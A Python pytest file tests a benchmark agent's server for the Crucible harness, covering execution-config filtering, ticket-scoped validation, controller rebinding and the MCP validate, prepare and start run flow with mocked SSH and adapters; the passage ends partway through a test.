from __future__ import annotations

import asyncio
import json
import os
from dataclasses import dataclass
from unittest.mock import AsyncMock, Mock

import pytest

from agents.benchmark.server import (
    _apply_runfile_safety_directives,
    _validate_run_command,
)
from agents.mcp_client import MCPToolCallError
from providers.skills.base import RunfileTemplate
from providers.skills.gateway import OrganizationSkillResolver
from tests.conftest import MockSkillProvider, MockSSHExecutor, make_benchmark_handlers


@pytest.fixture(autouse=True)
def _crucible_ticket_context(tmp_path, monkeypatch):
    import agents.benchmark.server as server
    import paths

    original_api_token = os.environ.get("AGENTIC_PERF_API_TOKEN")
    monkeypatch.setattr(paths, "TRACE_DB_PATH", tmp_path / "trace.db")
    monkeypatch.delenv("AGENTIC_PERF_API_TOKEN", raising=False)
    monkeypatch.delenv("TICKET_ID", raising=False)

    monkeypatch.setattr(
        server,
        "_ticket",
        {"custom_fields": {"directives": {"harness": "crucible"}}},
    )
    try:
        yield
    finally:
        # Ticket-scoped helpers may load the sandbox token and export it to
        # os.environ. monkeypatch.delenv cannot undo a value written after it
        # deleted an initially absent variable, so restore the process value
        # explicitly to keep subsequent unit tests independent.
        if original_api_token is None:
            os.environ.pop("AGENTIC_PERF_API_TOKEN", None)
        else:
            os.environ["AGENTIC_PERF_API_TOKEN"] = original_api_token


@pytest.fixture
def mock_provider() -> MockSkillProvider:
    return MockSkillProvider(
        private_config={
            "crucible": {
                "execution": {
                    "controller_required": True,
                    "run_command": "crucible run",
                    "endpoint_type": "remotehosts",
                    "endpoint_user": "root",
                    # A stale value must be ignored for Crucible.
                    "default_userenv": "fedora42",
                    "default_osruntime": "podman",
                    "pre_run": ["ssh_key_setup"],
                    "userenv_discovery": {
                        "required": True,
                        "command": "crucible userenvs list",
                    },
                    "run_file_format": "json",
                    "results_dir_pattern": "/var/lib/crucible/run/*",
                },
            },
            "zathras": {
                "execution": {
                    "controller_required": True,
                    "run_command": "/opt/zathras/bin/burden",
                    "endpoint_type": "local",
                    "endpoint_user": "root",
                    "pre_run": ["ssh_key_setup"],
                    "run_file_format": "yaml_scenario",
                    "results_dir_pattern": "/tmp/results_*",
                },
            },
        },
        runfile_template=RunfileTemplate(
            benchmark="fio", template={"harness": "crucible"}
        ),
    )


@pytest.fixture
def handlers(mock_provider):
    return make_benchmark_handlers(
        ssh=MockSSHExecutor(),
        skill_provider=mock_provider,
    )


def test_no_host_mounts_directive_removes_the_key_from_nested_runfile(monkeypatch):
    import agents.benchmark.server as srv

    monkeypatch.setattr(
        srv,
        "_ticket",
        {"custom_fields": {"directives": {"no_host_mounts": True}}},
    )
    original = {
        "remotes": [
            {"config": {"settings": {"host-mounts": [], "disable-tools": True}}}
        ]
    }

    sanitized = _apply_runfile_safety_directives(original)

    assert "host-mounts" not in sanitized["remotes"][0]["config"]["settings"]
    assert sanitized["remotes"][0]["config"]["settings"]["disable-tools"] is True
    assert original["remotes"][0]["config"]["settings"]["host-mounts"] == []


def test_controller_host_prefers_ssh_address_to_assigned_address(monkeypatch):
    import agents.benchmark.server as srv

    monkeypatch.setattr(
        srv,
        "_ticket",
        {
            "custom_fields": {
                "ssh_hardware_ips": {"controller": "public-controller"},
                "assigned_hardware_ips": {"controller": "private-controller"},
            }
        },
    )

    assert srv._controller_host() == "public-controller"


@pytest.mark.asyncio
async def test_get_execution_config_crucible(handlers):
    result = await handlers["get_execution_config"](harness_name="crucible")
    assert result["found"] is True
    assert result["controller_required"] is True
    assert result["endpoint_type"] == "remotehosts"
    assert result["endpoint_user"] == "root"
    assert result["default_userenv"] == "fedora42"
    assert result["default_osruntime"] == "podman"
    assert result["run_file_format"] == "json"
    assert result["results_dir_pattern"] == "/var/lib/crucible/run/*"
    assert "run_command" not in result
    assert result["pre_run"] == []
    assert result["userenv_discovery"]["required"] is True


@pytest.mark.parametrize("harness_name", ["crucible", "Crucible", " CRUCIBLE "])
@pytest.mark.asyncio
async def test_get_execution_config_filters_only_legacy_crucible_pre_run(
    harness_name: str,
) -> None:
    provider = MockSkillProvider(
        private_config={
            "crucible": {
                "execution": {
                    "controller_required": True,
                    "endpoint_type": "remotehosts",
                    "pre_run": [
                        "ssh_key_setup",
                        {"name": "ssh_key_setup", "method": "copy_controller_ssh_key"},
                        "verify_access",
                        {"name": "check_service", "method": "probe"},
                    ],
                }
            }
        }
    )
    handlers = make_benchmark_handlers(ssh=MockSSHExecutor(), skill_provider=provider)

    result = await handlers["get_execution_config"](harness_name=harness_name)

    assert result["pre_run"] == [
        "verify_access",
        {"name": "check_service", "method": "probe"},
    ]


@pytest.mark.parametrize(
    ("pre_run", "expected"),
    [
        ({"name": " SSH_KEY_SETUP ", "method": "copy"}, []),
        ({"name": "verify", "method": "probe"}, {"name": "verify", "method": "probe"}),
        ({"ssh_key_setup": True}, {}),
        ({" SSH_Key_Setup ": {"method": "copy"}, "verify": False}, {"verify": False}),
        ([" SSH_KEY_SETUP ", {"name": "Ssh_Key_Setup"}, "verify"], ["verify"]),
        ("ssh_key_setup", []),
        ({"steps": [" SSH_KEY_SETUP "]}, {"steps": []}),
        (
            {
                "groups": [
                    {
                        "steps": [
                            ["verify", {"name": " Ssh_Key_Setup "}],
                            {" SSH_KEY_SETUP ": True},
                        ],
                        "options": {
                            "prepare": {"name": "ssh_key_setup", "method": "copy"},
                            "check": {"name": "probe", "label": " SSH_KEY_SETUP "},
                            "enabled": False,
                        },
                    }
                ]
            },
            {
                "groups": [
                    {
                        "steps": [["verify"], {}],
                        "options": {
                            "check": {"name": "probe", "label": " SSH_KEY_SETUP "},
                            "enabled": False,
                        },
                    }
                ]
            },
        ),
        ("unsupported", "unsupported"),
        (42, 42),
        (None, None),
    ],
)
@pytest.mark.asyncio
async def test_crucible_pre_run_shapes(pre_run: object, expected: object) -> None:
    provider = MockSkillProvider(
        private_config={"crucible": {"execution": {"pre_run": pre_run}}}
    )
    handlers = make_benchmark_handlers(ssh=MockSSHExecutor(), skill_provider=provider)
    result = await handlers["get_execution_config"](harness_name="crucible")
    assert result["pre_run"] == expected


@pytest.mark.asyncio
async def test_get_skill_context_reads_filtered_execution_view(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import agents.benchmark.server as server

    monkeypatch.setenv("TICKET_ID", "PERF-config-view")
    monkeypatch.setattr(
        server, "_crucible_context", Mock(get_runfile_contract=lambda: {})
    )
    provider = MockSkillProvider(
        private_config={
            "crucible": {
                "execution": {
                    "pre_run": {"ssh_key_setup": True, "verify": {"method": "probe"}}
                }
            }
        }
    )
    provider.organization_resolver = OrganizationSkillResolver.from_instance_config({})
    get_context = make_benchmark_handlers(
        ssh=MockSSHExecutor(), skill_provider=provider
    )["get_skill_context"]
    bootstrap = await get_context(subject="harness/crucible", operation="bootstrap")
    ref = next(
        view["ref"]
        for view in bootstrap["configuration_views"]
        if view["name"] == "execution"
    )
    result = await get_context(subject="harness/crucible", operation="read", ref=ref)
    content = result["document"]["content"]
    assert "ssh_key_setup" not in content
    assert json.loads(content)["pre_run"] == {"verify": {"method": "probe"}}


@pytest.mark.asyncio
async def test_get_execution_config_zathras(handlers):
    result = await handlers["get_execution_config"](harness_name="zathras")
    assert result["found"] is True
    assert result["harness"] == "zathras"
    assert result["pre_run"] == ["ssh_key_setup"]
    assert result["run_command"] == "/opt/zathras/bin/burden"
    assert result["run_file_format"] == "yaml_scenario"
    assert result["userenv_discovery"] == {}


@pytest.mark.asyncio
async def test_get_execution_config_not_found(handlers):
    result = await handlers["get_execution_config"](harness_name="unknown_harness")
    assert result["found"] is False


@pytest.mark.asyncio
async def test_no_generate_run_file_tool(handlers):
    assert "generate_run_file" not in handlers


@pytest.mark.asyncio
async def test_no_validate_run_file_tool(handlers):
    assert "validate_run_file" not in handlers


@dataclass
class _CrucibleMCPSettings:
    result_readiness_timeout_seconds: int = 0


class BenchmarkMCP:
    contract_info = {
        "mcp_contract_version": "3",
        "execution_supported": True,
    }
    settings = _CrucibleMCPSettings()

    def __init__(
        self,
        *,
        valid: bool = True,
        errors: list[str] | None = None,
        statuses: list[dict] | None = None,
        expire_first_start: bool = False,
        validate_too_large: bool = False,
        prepare_too_large: bool = False,
        launch=None,
        run_error=None,
        prepare_error=None,
        retry_start_error=None,
        retry_prepare_error=None,
        validation_response: dict[str, object] | None = None,
        logs: list[dict] | None = None,
    ) -> None:
        self.valid = valid
        self.errors = errors or []
        self.statuses = statuses or [
            {
                "state": "completed",
                "result_status": "available",
                "cdm_run_id": "cdm-run-1",
                "rickshaw_run_id": "rickshaw-run-1",
                "run_directory": "/var/lib/crucible/run/one",
            }
        ]
        self.expire_first_start = expire_first_start
        self.validate_too_large = validate_too_large
        self.prepare_too_large = prepare_too_large
        self.launch = launch
        self.run_error = run_error
        self.prepare_error = prepare_error
        self.retry_start_error = retry_start_error
        self.retry_prepare_error = retry_prepare_error
        self.validation_response = validation_response
        self.log_responses = logs or [{"text": "progress line", "next_offset": None}]
        self.calls: list[tuple[str, dict]] = []
        self.prepare_count = 0
        self.start_count = 0
        self.jobs_by_key: dict[str, dict] = {}

    async def health_check(self) -> None:
        """Healthy legacy controller: reachable, but no no-key contract."""

    async def call_tool(self, name: str, arguments: dict) -> str:
        self.calls.append((name, arguments))
        if name == "validate_run":
            if self.validate_too_large:
                raise MCPToolCallError(
                    json.dumps({"code": "too_large"}), "request_too_large"
                )
            if self.validation_response is not None:
                return json.dumps(self.validation_response)
            return json.dumps({"valid": self.valid, "errors": self.errors})
        if name == "prepare_run":
            if self.prepare_error is not None:
                raise self.prepare_error
            if self.prepare_count > 0 and self.retry_prepare_error is not None:
                raise self.retry_prepare_error
            if self.prepare_too_large:
                raise MCPToolCallError(
                    json.dumps({"code": "too_large"}), "request_too_large"
                )
            self.prepare_count += 1
            return json.dumps(
                {
                    "validation": {"valid": True},
                    "plan_handle": f"plan-{self.prepare_count}",
                }
            )
        if name == "start_run":
            if self.launch is not None:
                await self.launch()
            if self.start_count > 0 and self.retry_start_error is not None:
                raise self.retry_start_error
            if self.run_error is not None:
                raise self.run_error
            self.start_count += 1
            if self.expire_first_start and self.start_count == 1:
                raise MCPToolCallError(
                    json.dumps({"code": "expired_plan_handle"}),
                    "ambiguous_after_send",
                )
            key = arguments["idempotency_key"]
            job = self.jobs_by_key.get(key)
            created = job is None
            if created:
                job = {"mcp_job_id": f"mcp-job-{len(self.jobs_by_key) + 1}"}
                self.jobs_by_key[key] = job
            return json.dumps({"created": created, "job": job})
        if name == "get_run_status":
            index = min(
                sum(1 for tool, _ in self.calls if tool == "get_run_status") - 1,
                len(self.statuses) - 1,
            )
            return json.dumps(self.statuses[index])
        if name == "get_run_logs":
            log_index = min(
                sum(1 for tool, _ in self.calls if tool == "get_run_logs") - 1,
                len(self.log_responses) - 1,
            )
            return json.dumps(self.log_responses[log_index])
        if name == "get_run_summary":
            return json.dumps({"summary": {"result": "pass"}})
        raise AssertionError(f"unexpected MCP tool {name}")


class ReusableOperationGuard:
    records: dict[str, dict] = {}

    def __init__(self, key: str, request_hash: str, _owner: str) -> None:
        self.key = key
        self.request_hash = request_hash

    async def acquire(self) -> tuple[dict, str]:
        return self.records.get(self.key, {"external_ids": {}}), "acquired"

    async def peek_terminal(self) -> dict | None:
        record = self.records.get(self.key)
        if record is not None and record.get("result_descriptor") is not None:
            return {"request_hash": self.request_hash, **record}
        return None

    async def transition(self, _action: str, record: dict, **kwargs: object) -> dict:
        updated = dict(record)
        external_ids = kwargs.get("external_ids")
        if isinstance(external_ids, dict):
            updated["external_ids"] = {
                **(updated.get("external_ids") or {}),
                **external_ids,
            }
        self.records[self.key] = updated
        return updated

    async def terminalize(
        self, record: dict, _outcome: str, descriptor: dict | None = None
    ) -> bool:
        updated = dict(record)
        if descriptor is not None:
            updated["result_descriptor"] = descriptor
        self.records[self.key] = updated
        return True

    async def start_renewal(self, _record: dict) -> None:
        return None

    async def close(self) -> None:
        return None


@pytest.fixture
def benchmark_mcp(tmp_path, monkeypatch):
    import agents.benchmark.server as server
    import paths

    monkeypatch.setattr(paths, "TRACE_DB_PATH", tmp_path / "trace.db")
    monkeypatch.delenv("AGENTIC_PERF_API_TOKEN", raising=False)
    monkeypatch.delenv("TICKET_ID", raising=False)

    monkeypatch.setattr(
        server,
        "observe_crucible_run_keys",
        AsyncMock(return_value=("present", "absent")),
    )
    adapter = BenchmarkMCP()
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    return adapter


def _benchmark_handlers_with_mcp():
    return make_benchmark_handlers(
        ssh=MockSSHExecutor(),
        skill_provider=MockSkillProvider(),
    )


@pytest.mark.asyncio
async def test_validate_benchmark_uses_mcp_without_execution(benchmark_mcp):
    handlers = _benchmark_handlers_with_mcp()
    run_file = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
    }

    result = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file=run_file,
        harness="crucible",
    )

    assert result["status"] == "valid"
    assert result["valid"] is True
    assert result["validation_id"].startswith("val-")
    assert benchmark_mcp.calls == [("validate_run", {"document": run_file})]


@pytest.mark.asyncio
async def test_pre_registry_ticket_before_first_validation_gets_recovery_path(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "id": "PERF-PRE-REGISTRY-VALIDATION",
        "status": "executing_benchmark",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "ssh_hardware_ips": {"controller": "198.51.100.10"},
            "resource_provider": "quads",
            "resource_reservation_id": "reservation-legacy-1",
        },
    }
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(
        server,
        "_refresh_ticket_for_validation",
        AsyncMock(return_value=(ticket, None)),
    )

    result = await _benchmark_handlers_with_mcp()["validate_benchmark"](
        controller_ref="H1",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "failed"
    assert "allocated before host references were recorded" in result["errors"][0]
    assert "verified reservation evidence" in result["errors"][0]
    assert benchmark_mcp.calls == []


@pytest.mark.asyncio
async def test_ticket_object_without_ticket_id_fails_closed_before_validation_or_launch(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server
    import agents.server_utils

    monkeypatch.delenv("TICKET_ID", raising=False)
    ticket = {
        "id": "PERF-MISSING-TICKET-ENV",
        "status": "executing_benchmark",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
            },
        },
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    claim_fence = AsyncMock(return_value=None)
    monkeypatch.setattr(server, "_claim_host_bindings_launch_fence", claim_fence)

    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file={"benchmarks": [{"name": "uperf"}], "tags": {}},
        harness="crucible",
    )
    assert validation["status"] == "failed"
    assert validation["reason_code"] == "ticket_context_unavailable"
    assert (
        "Reconnect through the ticket-scoped benchmark agent" in validation["errors"][0]
    )
    assert benchmark_mcp.calls == []

    monkeypatch.setenv("TICKET_ID", "PERF-OTHER-TICKET")
    resolved, mismatch = server._resolve_controller_reference(
        "controller.example", ticket
    )
    assert resolved is None
    assert "does not match TICKET_ID" in mismatch
    monkeypatch.delenv("TICKET_ID")

    # An active ticket returned by state verification is also scoped, even if
    # the initial cached object was empty.
    monkeypatch.setattr(server, "_ticket", {"custom_fields": ticket["custom_fields"]})
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )
    monkeypatch.setattr(
        server, "_crucible_identity_preflight", AsyncMock(return_value=None)
    )
    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id="val-missing-ticket-context",
        harness="crucible",
    )
    assert result["status"] == "rejected"
    assert result["reason_code"] == "ticket_context_unavailable"
    assert benchmark_mcp.calls == []
    claim_fence.assert_not_awaited()


@pytest.mark.asyncio
async def test_validate_rejects_cached_ticket_id_drift_before_refresh_or_mcp_call(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    cached_ticket = {
        "id": "PERF-CACHED-A",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller-a.example"},
            "host_bindings": {
                "H1": {"host": "controller-a.example", "roles": ["controller"]}
            },
        },
    }
    refreshed_ticket = {
        "id": "PERF-AUTH-B",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller-b.example"},
            "host_bindings": {
                "H1": {"host": "controller-b.example", "roles": ["controller"]}
            },
        },
    }
    monkeypatch.setenv("TICKET_ID", refreshed_ticket["id"])
    monkeypatch.setattr(server, "_ticket", cached_ticket)
    refresh = AsyncMock(return_value=(refreshed_ticket, None))
    monkeypatch.setattr(server, "_refresh_ticket_for_validation", refresh)
    benchmark_mcp.controller = "controller-a.example"
    benchmark_mcp.ticket_id = cached_ticket["id"]

    result = await _benchmark_handlers_with_mcp()["validate_benchmark"](
        controller_ref="H1",
        run_file={"benchmarks": [{"name": "uperf"}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "failed"
    assert result["reason_code"] == "ticket_context_unavailable"
    assert "does not match TICKET_ID" in result["errors"][0]
    refresh.assert_not_awaited()
    assert benchmark_mcp.calls == []


@pytest.mark.asyncio
async def test_validate_rebinds_crucible_adapter_to_refreshed_controller(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server
    from agents.crucible_mcp import CrucibleMCPAdapter

    ticket_id = "PERF-CONTROLLER-REBOUND"
    old_ticket = {
        "id": ticket_id,
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller-a.example"},
            "host_bindings": {
                "H1": {"host": "controller-a.example", "roles": ["controller"]}
            },
        },
    }
    current_ticket = {
        "id": ticket_id,
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller-b.example"},
            "host_bindings": {
                "H1": {"host": "controller-b.example", "roles": ["controller"]}
            },
        },
    }

    class BoundAdapter(CrucibleMCPAdapter):
        def __init__(self, controller: str, ticket_id: str):
            super().__init__(controller=controller, ticket_id=ticket_id)
            self.calls = []
            self.closed = False

        async def health_check(self):
            return None

        async def call_tool(self, name, arguments):
            self.calls.append((name, arguments))
            return json.dumps({"valid": False, "errors": ["test validation result"]})

        async def close(self):
            self.closed = True

    previous_adapter = BoundAdapter("controller-a.example", ticket_id)
    refreshed_adapter = BoundAdapter("controller-b.example", ticket_id)
    rebind_calls = []

    def create_rebound_adapter(*, controller, ticket_id, agent_id):
        rebind_calls.append((controller, ticket_id, agent_id))
        return refreshed_adapter

    monkeypatch.setenv("TICKET_ID", ticket_id)
    monkeypatch.setattr(server, "_ticket", old_ticket)
    monkeypatch.setattr(server, "_crucible_mcp", previous_adapter)
    monkeypatch.setattr(
        "agents.server_utils.assert_ticket_active",
        AsyncMock(return_value=current_ticket),
    )
    monkeypatch.setattr(
        CrucibleMCPAdapter,
        "from_config",
        classmethod(lambda cls, **kwargs: create_rebound_adapter(**kwargs)),
    )

    result = await _benchmark_handlers_with_mcp()["validate_benchmark"](
        controller_ref="H1",
        run_file={"benchmarks": [{"name": "uperf"}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] != "valid"
    assert rebind_calls == [("controller-b.example", ticket_id, "benchmark-agent")]
    assert previous_adapter.closed
    assert previous_adapter.calls == []
    assert [name for name, _ in refreshed_adapter.calls] == ["validate_run"]


@pytest.mark.asyncio
async def test_validate_benchmark_maps_structured_mcp_errors(monkeypatch):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(valid=False, errors=["invalid endpoint schema"])
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file={"bad": True, "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "invalid"
    assert result["valid"] is False
    assert result["errors"] == ["invalid endpoint schema"]
    assert adapter.calls[0][0] == "validate_run"


@pytest.mark.asyncio
async def test_validate_benchmark_rejects_contradictory_valid_false_with_valid_status(
    monkeypatch,
):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(validation_response={"valid": False, "status": "valid"})
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "invalid"
    assert result["valid"] is False
    assert "validation_id" not in result


@pytest.mark.asyncio
async def test_validate_benchmark_uses_status_fallback_when_valid_absent(monkeypatch):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(validation_response={"status": "valid"})
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "valid"
    assert result["valid"] is True
    assert result["validation_id"].startswith("val-")


@pytest.mark.asyncio
async def test_validate_benchmark_rejects_missing_tags_before_controller_io():
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(
        ssh=ssh,
        skill_provider=MockSkillProvider(),
    )

    result = await handlers["validate_benchmark"](
        controller="10.0.0.1",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}]},
        harness="crucible",
    )

    assert result["status"] == "invalid"
    assert result["valid"] is False
    assert result["errors"] == ["missing required top-level key: tags"]
    assert ssh.calls == []


@pytest.mark.asyncio
async def test_validate_benchmark_rejects_unsupported_harness(handlers):
    result = await handlers["validate_benchmark"](
        controller="10.0.0.1", run_file={}, harness="zathras"
    )

    assert result["status"] == "unsupported"
    assert result["valid"] is False


@pytest.mark.asyncio
async def test_crucible_execution_uses_prepare_start_and_distinct_ids(benchmark_mcp):
    handlers = _benchmark_handlers_with_mcp()
    run_file = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
    }
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file=run_file,
            harness="crucible",
        )
    )["validation_id"]
    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "completed"
    assert result["execution_transport"] == "crucible_mcp"
    assert result["mcp_contract_version"] == "3"
    assert result["crucible_mcp_job_id"] == "mcp-job-1"
    assert result["crucible_idempotency_key"].endswith(f":crucible:{validation_id}")
    assert result["run_id"] == "cdm-run-1"
    assert result["rickshaw_run_id"] == "rickshaw-run-1"
    assert result["run_path"] == "/var/lib/crucible/run/one"
    assert result["result_summary"] == {"result": "pass"}
    tool_names = [name for name, _ in benchmark_mcp.calls]
    assert tool_names == [
        "validate_run",
        "prepare_run",
        "start_run",
        "get_run_status",
        "get_run_logs",
        "get_run_summary",
    ]
    prepare = benchmark_mcp.calls[1]
    start = benchmark_mcp.calls[2]
    assert prepare[1] == {"document": run_file, "persist": True}
    assert start[1] == {
        "idempotency_key": result["crucible_idempotency_key"],
        "document": run_file,
        "plan_handle": "plan-1",
    }


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "ticket_id", ["", "PERF-STORED-INTENT"], ids=["ticketless", "approved"]
)
async def test_reference_runfile_is_validated_approved_and_launched_resolved(
    benchmark_mcp: BenchmarkMCP, monkeypatch: pytest.MonkeyPatch, ticket_id: str
) -> None:
    import agents.benchmark.server as server
    import agents.server_utils
    from providers.execution import AuditedAsyncHTTPClient

    ticket = {
        "status": "executing_benchmark",
        "summary": "benchmark with trusted endpoints",
        "description": "Use the registered client and server endpoints.",
        "custom_fields": {
            "directives": {
                "harness": "crucible",
                "user_pre_run_approval": bool(ticket_id),
            },
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
                "H2": {"host": "client.example", "roles": ["client"]},
                "H3": {"host": "server.example", "roles": ["server"]},
            },
            "claim": {"claim_id": "attempt-1"},
        },
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(
        server, "_terminal_replay_payload", AsyncMock(return_value=None)
    )
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )

    monkeypatch.setattr(ReusableOperationGuard, "records", {})
    operation = Mock(wraps=ReusableOperationGuard)
    monkeypatch.setattr(server, "_BenchmarkOperation", operation)
    claim_launch_fence = AsyncMock(return_value=None)
    release_launch_fence = AsyncMock(return_value=None)
    monkeypatch.setattr(server, "_claim_host_bindings_launch_fence", claim_launch_fence)
    monkeypatch.setattr(
        server, "_release_host_bindings_launch_fence", release_launch_fence
    )
    monkeypatch.setattr(
        server.asyncio,
        "sleep",
        AsyncMock(return_value=None),
    )

    requested = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
        "endpoints": [
            {
                "type": "remotehosts",
                "remotes": [
                    {
                        "engines": [{"role": "client"}],
                        "config": {"host_ref": "H2"},
                    },
                    {
                        "engines": [{"role": "server"}],
                        "config": {"host_ref": "H3"},
                    },
                ],
            }
        ],
    }
    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        run_file=requested,
        controller_ref="H1",
        harness="crucible",
    )
    assert validation["status"] == "valid"
    validated_document = next(
        arguments["document"]
        for name, arguments in benchmark_mcp.calls
        if name == "validate_run"
    )
    assert validated_document["endpoints"][0]["remotes"][0]["config"]["host"] == (
        "client.example"
    )
    assert "host_ref" not in validated_document["endpoints"][0]["remotes"][0]["config"]

    validation_id = validation["validation_id"]
    record = server._validation_records[validation_id]
    fields = ticket["custom_fields"]
    fields["benchmark_validations"] = {
        "version": 1,
        "active_validation_id": validation_id,
        "records": {validation_id: record},
    }
    launch = {"controller_ref": "H1", "validation_id": validation_id}
    if ticket_id:
        ticket["id"] = ticket_id
        monkeypatch.setenv("TICKET_ID", ticket_id)
        record["crucible_idempotency_key"] = f"{ticket_id}:crucible:{validation_id}"
        approval_id = "apr-" + "a" * 32
        fields["approval_requests"] = {
            approval_id: {
                "approval_request_id": approval_id,
                "validation_id": validation_id,
                "status": "approved",
            },
        }
        launch["approval_request_id"] = approval_id
        post = AsyncMock(return_value=Mock(status_code=200))
        monkeypatch.setattr(AuditedAsyncHTTPClient, "post", post)

        rejected = await handlers["execute_benchmark"](
            **launch, run_command="crucible run"
        )
        assert rejected["status"] == "rejected"
        assert rejected["reason_code"] == "execution_intent_mismatch"
        assert "omit run_command" in rejected["message"]
        assert "same validation_id and approval_request_id" in rejected["message"]
        assert "fresh validation and authorization" in rejected["message"]
        operation.assert_not_called()
        post.assert_not_awaited()
        assert [name for name, _ in benchmark_mcp.calls] == ["validate_run"]

    result = await handlers["execute_benchmark"](**launch)
    assert result["status"] == "completed", result
    assert benchmark_mcp.start_count == 1
    if ticket_id:
        consume, lifecycle = post.await_args_list
        assert consume.args[0].endswith(f"/approvals/{approval_id}/consume")
        assert consume.kwargs["json"]["validation_id"] == validation_id
        assert lifecycle.args[0].endswith(f"/tickets/{ticket_id}/comments")
        assert "Crucible SSH key lifecycle" in lifecycle.kwargs["json"]["body"]
        claim_launch_fence.assert_awaited_once()
        release_launch_fence.assert_awaited_once()
    else:
        claim_launch_fence.assert_not_awaited()
        release_launch_fence.assert_not_awaited()
    prepare_document = next(
        arguments["document"]
        for name, arguments in benchmark_mcp.calls
        if name == "prepare_run"
    )
    start_document = next(
        arguments["document"]
        for name, arguments in benchmark_mcp.calls
        if name == "start_run"
    )
    assert prepare_document == validated_document == start_document
    assert all(
        "host_ref" not in remote["config"]
        for endpoint in prepare_document["endpoints"]
        for remote in endpoint["remotes"]
    )


@pytest.mark.asyncio
async def test_runfile_validation_fails_if_registry_changes_during_controller_validation(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
                "H2": {"host": "client.example", "roles": ["client"]},
            },
        }
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(server, "_validation_records", {})
    original_call = benchmark_mcp.call_tool

    async def change_binding_during_validation(name, arguments):
        result = await original_call(name, arguments)
        if name == "validate_run":
            ticket["custom_fields"]["host_bindings"]["H2"]["host"] = (
                "changed-client.example"
            )
        return result

    monkeypatch.setattr(benchmark_mcp, "call_tool", change_binding_during_validation)
    handlers = _benchmark_handlers_with_mcp()
